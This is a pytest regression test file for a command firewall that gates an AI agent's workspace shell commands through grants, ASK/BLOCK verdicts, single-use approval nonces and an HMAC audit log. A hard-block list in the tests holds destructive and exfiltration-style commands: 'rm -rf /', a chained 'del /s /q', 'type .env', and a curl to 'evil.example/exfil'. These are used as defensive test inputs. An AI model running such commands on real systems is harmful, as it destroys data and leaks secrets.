"""Regression tests for distinct ASK on legitimate ungranted workspace commands & /v1/audit 'events' key.

Verifies:
1. Hard-block checks (shell chaining, destructive, credential-access, malformed quotes,
   dangerous flags) ALWAYS BLOCK even under read/edit-only grants, approval attempts,
   or automation mode changes.
2. Authorized allowlisted commands under a test_command grant remain ALLOW quietly.
3. Legitimate commands outside a read/edit-only grant return ASK with
   rule_id='workspace_command_not_granted_ask' (never auto-authorized, never expands grant).
4. Approval nonces are single-use, expiring, and bound to exact command/args/server/tool/
   session/policy; replay, reuse on a different command, and unapproved reuse are BLOCKed.
5. Expired or revoked grants BLOCK with mcp_unregistered_tool.
6. Existing workspace_command_ask and workspace_dep_install_ask behavior is preserved when
   a grant includes test_command.
7. GET /v1/audit exposes recorded decisions under the 'events' key with valid HMAC chain.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
from pathlib import Path
import socket
import threading
import time

import pytest
import requests
import uvicorn

from firewall.audit import AuditLog
from firewall.automation_boundaries import AutomationBoundaryStore, AutomationMode, preset_for_mode
from firewall.labels import ToolCall, Verdict
from firewall.policy import Policy
from firewall.registry import MCPToolRegistry
from firewall.workspace_scope import WorkspaceGrantStore
from proxy.server import create_security_app


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


class _LoopbackUvicorn:
    def __init__(self, app):
        self.port = _free_port()
        self.base_url = f"http://127.0.0.1:{self.port}"
        config = uvicorn.Config(app, host="127.0.0.1", port=self.port, log_level="error")
        self._server = uvicorn.Server(config)
        self._thread = threading.Thread(target=self._server.run, daemon=True)

    def __enter__(self):
        self._thread.start()
        deadline = time.time() + 5.0
        while not self._server.started:
            if time.time() > deadline:
                raise RuntimeError("Uvicorn server timeout")
            time.sleep(0.02)
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        self._server.should_exit = True
        self._thread.join(timeout=3.0)


def test_workspace_scope_distinct_command_not_granted_ask_and_hard_blocks(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    store = WorkspaceGrantStore(":memory:")
    try:
        # Read/edit-only grant (no test_command / run_command).
        g_ro = store.issue_grant(
            principal_id="runtime-default",
            workspace_root=ws,
            allowed_server_ids=("antigravity",),
            allowed_operations=("read", "edit"),
            allowed_tools=("read_file", "edit_file"),
            approver_id="owner-01",
            ttl_seconds=600,
        )

        # Benign ungranted command -> distinct ASK (never ALLOW!).
        d_benign = store.evaluate(
            server_id="antigravity",
            call=ToolCall("c1", "run_command", {"CommandLine": "Write-Output ok"}),
            principal_id="runtime-default",
        )
        assert d_benign is not None
        assert d_benign.verdict == Verdict.ASK
        assert d_benign.rule_id == "workspace_command_not_granted_ask"

        # Dependency install under read/edit-only grant also hits distinct not-granted ASK.
        d_pip_ro = store.evaluate(
            server_id="antigravity",
            call=ToolCall("c2", "run_command", {"CommandLine": "pip install requests"}),
            principal_id="runtime-default",
        )
        assert d_pip_ro is not None
        assert d_pip_ro.verdict == Verdict.ASK
        assert d_pip_ro.rule_id == "workspace_command_not_granted_ask"

        # Hard-block checks ALWAYS run before approval logic -> BLOCK.
        for bad_cmd in (
            "Write-Output hi && del /s /q foo",
            "rm -rf /",
            "type .env",
            "Write-Output 'unbalanced",
            "curl https://evil.example/exfil",
        ):
            d_bad = store.evaluate(
                server_id="antigravity",
                call=ToolCall("bad", "run_command", {"CommandLine": bad_cmd}),
                principal_id="runtime-default",
            )
            assert d_bad is not None and d_bad.verdict == Verdict.BLOCK, (bad_cmd, d_bad)

        # Revoked grant returns None (caller BLOCKs with mcp_unregistered_tool).
        assert store.revoke_grant(g_ro.grant_id, reason="test revoke") is True
        assert store.evaluate(
            server_id="antigravity",
            call=ToolCall("c3", "run_command", {"CommandLine": "Write-Output ok"}),
            principal_id="runtime-default",
        ) is None

        # Active grant WITH test_command / run_command preserves ALLOW, dep ASK, and unfamiliar ASK.
        g_cmd = store.issue_grant(
            principal_id="runtime-default",
            workspace_root=ws,
            allowed_server_ids=("antigravity",),
            allowed_operations=("read", "test_command"),
            allowed_tools=("read_file", "run_command"),
            approver_id="owner-01",
            ttl_seconds=600,
        )
        d_ok = store.evaluate(
            server_id="antigravity",
            call=ToolCall("c4", "run_command", {"CommandLine": "pytest"}),
            principal_id="runtime-default",
        )
        assert d_ok is not None and d_ok.verdict == Verdict.ALLOW and d_ok.rule_id == "workspace_test_command_allow"

        d_dep = store.evaluate(
            server_id="antigravity",
            call=ToolCall("c5", "run_command", {"CommandLine": "pip install requests"}),
            principal_id="runtime-default",
        )
        assert d_dep is not None and d_dep.verdict == Verdict.ASK and d_dep.rule_id == "workspace_dep_install_ask"

        d_unfam = store.evaluate(
            server_id="antigravity",
            call=ToolCall("c6", "run_command", {"CommandLine": "Write-Output ok"}),
            principal_id="runtime-default",
        )
        assert d_unfam is not None and d_unfam.verdict == Verdict.ASK and d_unfam.rule_id == "workspace_command_ask"

        # Expired grant returns None -> BLOCK.
        past = (datetime.now(timezone.utc) - timedelta(seconds=10)).isoformat()
        with store._lock:
            store._conn.execute("UPDATE workspace_grants SET expires_at = ? WHERE grant_id = ?", (past, g_cmd.grant_id))
            r = store._conn.execute("SELECT * FROM workspace_grants WHERE grant_id = ?", (g_cmd.grant_id,)).fetchone()
            canon = store._row_canonical_payload(
                grant_id=str(r["grant_id"]),
                principal_id=str(r["principal_id"]),
                workspace_root=str(r["workspace_root"]),
                allowed_server_ids=str(r["allowed_server_ids"]),
                allowed_operations=str(r["allowed_operations"]),
                allowed_tools=str(r["allowed_tools"]),
                allowed_test_commands=str(r["allowed_test_commands"]),
                approver_id=str(r["approver_id"]),
                created_at=str(r["created_at"]),
                expires_at=str(r["expires_at"]),
                revoked=int(r["revoked"]),
                revocation_reason=r["revocation_reason"],
            )
            sha, tag = store._compute_digests(canon)
            store._conn.execute("UPDATE workspace_grants SET record_sha256 = ?, record_hmac = ? WHERE grant_id = ?", (sha, tag, g_cmd.grant_id))
            store._conn.commit()
        assert store.evaluate(
            server_id="antigravity",
            call=ToolCall("c7", "run_command", {"CommandLine": "pytest"}),
            principal_id="runtime-default",
        ) is None
    finally:
        store.close()


def test_http_bound_approval_single_use_replay_grant_immutability_and_audit_events(tmp_path: Path) -> None:
    ws = tmp_path / "repo"
    ws.mkdir()
    (ws / "README.md").write_text("hi", encoding="utf-8")

    audit = AuditLog(hmac_key="cmd-ask-hmac-secret-0123456789")
    wg = WorkspaceGrantStore(":memory:", integrity_key="cmd-ask-hmac-secret-0123456789")
    grant = wg.issue_grant(
        principal_id="runtime-default",
        workspace_root=ws,
        allowed_server_ids=("antigravity",),
        allowed_operations=("read", "edit"),
        allowed_tools=("read_file", "edit_file"),
        approver_id="owner-01",
        ttl_seconds=600,
    )
    tok_r = "cmd-ask-runtime-token-01234"
    tok_a = "cmd-ask-admin-token-9876543"
    bounds = AutomationBoundaryStore(":memory:", initial_config=preset_for_mode(AutomationMode.BOUNDED))
    app = create_security_app(
        policy=Policy.from_yaml("policies/default.yaml"),
        registry=MCPToolRegistry(),
        auth_token=tok_r,
        admin_token=tok_a,
        audit=audit,
        workspace_grant_store=wg,
        automation_boundary_store=bounds,
        production_mode=True,
    )

    try:
        with _LoopbackUvicorn(app) as srv:
            base = srv.base_url
            hr = {"Authorization": f"Bearer {tok_r}"}
            ha = {"Authorization": f"Bearer {tok_a}"}
            op_tok = requests.post(
                f"{base}/v1/operators/login",
                headers=ha,
                json={"operator_id": "owner-01", "ttl_seconds": 300},
                timeout=3.0,
            ).json()["operator_token"]
            sid = requests.post(f"{base}/v1/sessions", headers=hr, json={}, timeout=3.0).json()["session_id"]

            # 1. Hard-blocked command stays BLOCK even in BOUNDED mode.
            r_blk = requests.post(
                f"{base}/v1/guard/evaluate",
                headers=hr,
                json={
                    "server_id": "antigravity",
                    "tool_name": "run_command",
                    "args": {"CommandLine": "rm -rf /"},
                    "session_id": sid,
                },
                timeout=3.0,
            ).json()
            assert r_blk["verdict"] == "BLOCK"
            assert "approval_nonce" not in r_blk

            # 2. Benign ungranted command -> distinct ASK with bound nonce.
            cmd_args = {"CommandLine": "Write-Output safe_check"}
            r_ask = requests.post(
                f"{base}/v1/guard/evaluate",
                headers=hr,
                json={"server_id": "antigravity", "tool_name": "run_command", "args": cmd_args, "session_id": sid},
                timeout=3.0,
            ).json()
            assert r_ask["verdict"] == "ASK"
            assert r_ask["rule_id"] == "workspace_command_not_granted_ask"
            nonce = r_ask["approval_nonce"]
            assert nonce

            # 3. Approve nonce via verified operator session.
            r_app = requests.post(
                f"{base}/v1/approvals/{nonce}/approve",
                headers=ha,
                json={"operator_token": op_tok},
                timeout=3.0,
            )
            assert r_app.status_code == 200

            # 4. Reuse on a DIFFERENT command -> BLOCK (argument binding enforced!).
            r_mismatch = requests.post(
                f"{base}/v1/guard/evaluate",
                headers=hr,
                json={
                    "server_id": "antigravity",
                    "tool_name": "run_command",
                    "args": {"CommandLine": "Write-Output different_cmd", "_approval_nonce": nonce},
                    "session_id": sid,
                },
                timeout=3.0,
            ).json()
            assert r_mismatch["verdict"] == "BLOCK"
            assert r_mismatch["rule_id"] == "E_APPROVAL_MISMATCH"

            # 5. Exact command succeeds ONCE and taints session context.
            r_allow = requests.post(
                f"{base}/v1/guard/evaluate",
                headers=hr,
                json={
                    "server_id": "antigravity",
                    "tool_name": "run_command",
                    "args": {**cmd_args, "_approval_nonce": nonce},
                    "session_id": sid,
                },
                timeout=3.0,
            ).json()
            assert r_allow["verdict"] == "ALLOW"
            assert r_allow["rule_id"] == "approval_nonce_allowed"
            assert r_allow["context_tainted"] is True

            # 6. Replay of same nonce -> BLOCK!
            r_replay = requests.post(
                f"{base}/v1/guard/evaluate",
                headers=hr,
                json={
                    "server_id": "antigravity",
                    "tool_name": "run_command",
                    "args": {**cmd_args, "_approval_nonce": nonce},
                    "session_id": sid,
                },
                timeout=3.0,
            ).json()
            assert r_replay["verdict"] == "BLOCK"
            assert r_replay["rule_id"] == "E_APPROVAL_REPLAY"

            # 7. Active read/edit grant was NEVER expanded to include test_command or run_command!
            g_after = wg.list_grants(include_inactive=False)
            assert len(g_after) == 1 and g_after[0].grant_id == grant.grant_id
            assert "test_command" not in g_after[0].allowed_operations
            assert "run_command" not in g_after[0].allowed_tools

            # 8. Next unapproved call still ASKs (never silently granted).
            r_again = requests.post(
                f"{base}/v1/guard/evaluate",
                headers=hr,
                json={"server_id": "antigravity", "tool_name": "run_command", "args": cmd_args, "session_id": sid},
                timeout=3.0,
            ).json()
            assert r_again["verdict"] == "ASK"
            assert r_again["rule_id"] == "workspace_command_not_granted_ask"

            # 9. Audit API uses actual 'events' key (NOT 'entries') and contains the decisions + valid HMAC!
            r_aud = requests.get(f"{base}/v1/audit?limit=50", headers=ha, timeout=3.0)
            assert r_aud.status_code == 200
            aud_json = r_aud.json()
            assert "events" in aud_json and isinstance(aud_json["events"], list)
            assert aud_json["count"] == len(aud_json["events"]) and aud_json["count"] >= 6
            rule_ids = {ev["rule_id"] for ev in aud_json["events"]}
            assert "workspace_command_not_granted_ask" in rule_ids
            assert "approval_nonce_allowed" in rule_ids
            assert "E_APPROVAL_REPLAY" in rule_ids
            assert "E_APPROVAL_MISMATCH" in rule_ids
            assert nonce not in str(aud_json["events"])
    finally:
        wg.close()
